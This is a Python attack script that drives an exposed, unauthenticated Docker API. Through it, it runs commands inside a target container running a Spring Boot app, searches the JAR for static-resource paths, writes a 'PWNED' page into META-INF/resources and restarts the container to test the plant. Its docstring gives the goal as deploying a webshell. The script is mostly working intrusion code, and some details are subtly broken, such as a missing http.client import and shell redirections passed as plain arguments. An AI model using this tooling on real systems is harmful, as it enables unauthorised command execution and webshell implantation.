#!/usr/bin/env python3
"""Find Spring Boot static resource path and deploy webshell"""
import os
import json, urllib.request, time

BASE = os.environ.get("DOCKER_API_BASE", "http://127.0.0.1:2375")
cid = "24095e45a679"

def run(cmd):
    e = json.loads(urllib.request.urlopen(urllib.request.Request(
        BASE + f"/containers/{cid}/exec",
        data=json.dumps({"Cmd": cmd, "AttachStdout": True, "AttachStderr": True}).encode(),
        method="POST", headers={"Content-Type": "application/json"}), timeout=15).read())["Id"]
    time.sleep(0.3)
    raw = urllib.request.urlopen(urllib.request.Request(
        BASE + f"/exec/{e}/start",
        data=json.dumps({"Detach": False, "Tty": False}).encode(),
        method="POST", headers={"Content-Type": "application/json"}), timeout=15).read()
    out = []
    while len(raw) > 8:
        pl = int.from_bytes(raw[4:8], "big")
        out.append(raw[8:8+pl].decode("utf-8", "replace"))
        raw = raw[8+pl:]
    return "".join(out)

# 1. List ALL files in the JAR to find static resource paths
print("=== JAR content (BOOT-INF/classes/) ===")
r = run(["unzip", "-l", "/app/app.jar"])
lines = r.split("\n")
static_files = [l for l in lines if "static" in l.lower() or "public" in l.lower() or "resource" in l.lower() or "META-INF" in l.lower()]
for f in static_files:
    print(f)

# 2. Check for any existing static resources
print("\n=== Check embedded Tomcat config ===")
r = run(["unzip", "-p", "/app/app.jar", "BOOT-INF/classes/server.properties", "2>/dev/null"])
if r and "caution" not in r[:20]:
    print(r[:500])

# 3. Look for WebContent or webapp directories
print("\n=== Search for web directories ===")
r = run(["find", "/app", "-type", "d", "-name", "webapp", "-o", "-name", "WebContent", "-o", "-name", "resources", "-o", "-name", "static", "-o", "-name", "public", "-o", "-name", "templates", "2>/dev/null"])
print(r[:500])

# 4. Try to upload to META-INF/resources (Spring Boot standard)
print("\n=== Upload test.html to META-INF/resources ===")
upload = json.loads(urllib.request.urlopen(urllib.request.Request(
    BASE + f"/containers/{cid}/exec",
    data=json.dumps({"Cmd": ["/bin/sh", "-c", "mkdir -p /app/META-INF/resources && echo '<h1>PWNED</h1>' > /app/META-INF/resources/test.html && ls -la /app/META-INF/resources/"],
                      "AttachStdout": True, "AttachStderr": True}).encode(),
    method="POST", headers={"Content-Type": "application/json"}), timeout=15).read())
eid = upload.get("Id", "")
if eid:
    time.sleep(0.3)
    raw = urllib.request.urlopen(urllib.request.Request(
        BASE + f"/exec/{eid}/start",
        data=json.dumps({"Detach": False, "Tty": False}).encode(),
        method="POST", headers={"Content-Type": "application/json"}), timeout=15).read()
    out = []
    while len(raw) > 8:
        pl = int.from_bytes(raw[4:8], "big")
        out.append(raw[8:8+pl].decode("utf-8", "replace"))
        raw = raw[8+pl:]
    print("".join(out))

# 5. Restart and test
print("\n=== Restart container ===")
urllib.request.urlopen(urllib.request.Request(
    BASE + f"/containers/{cid}/restart", data=b"{}", method="POST",
    headers={"Content-Type": "application/json"}), timeout=15)
time.sleep(5)

print("\n=== Test /test.html ===")
conn = http.client.HTTPConnection("127.0.0.1", 8001, timeout=5)
conn.request("GET", "/test.html")
resp = conn.getresponse()
print(f"Status: {resp.status}")
body = resp.read().decode("utf-8","replace")
print(f"Body: {body[:300]}")
conn.close()

# 6. Also check META-INF/resources/
print("\n=== Test /META-INF/resources/test.html ===")
conn = http.client.HTTPConnection("127.0.0.1", 8001, timeout=5)
conn.request("GET", "/META-INF/resources/test.html")
resp = conn.getresponse()
print(f"Status: {resp.status}")
conn.close()
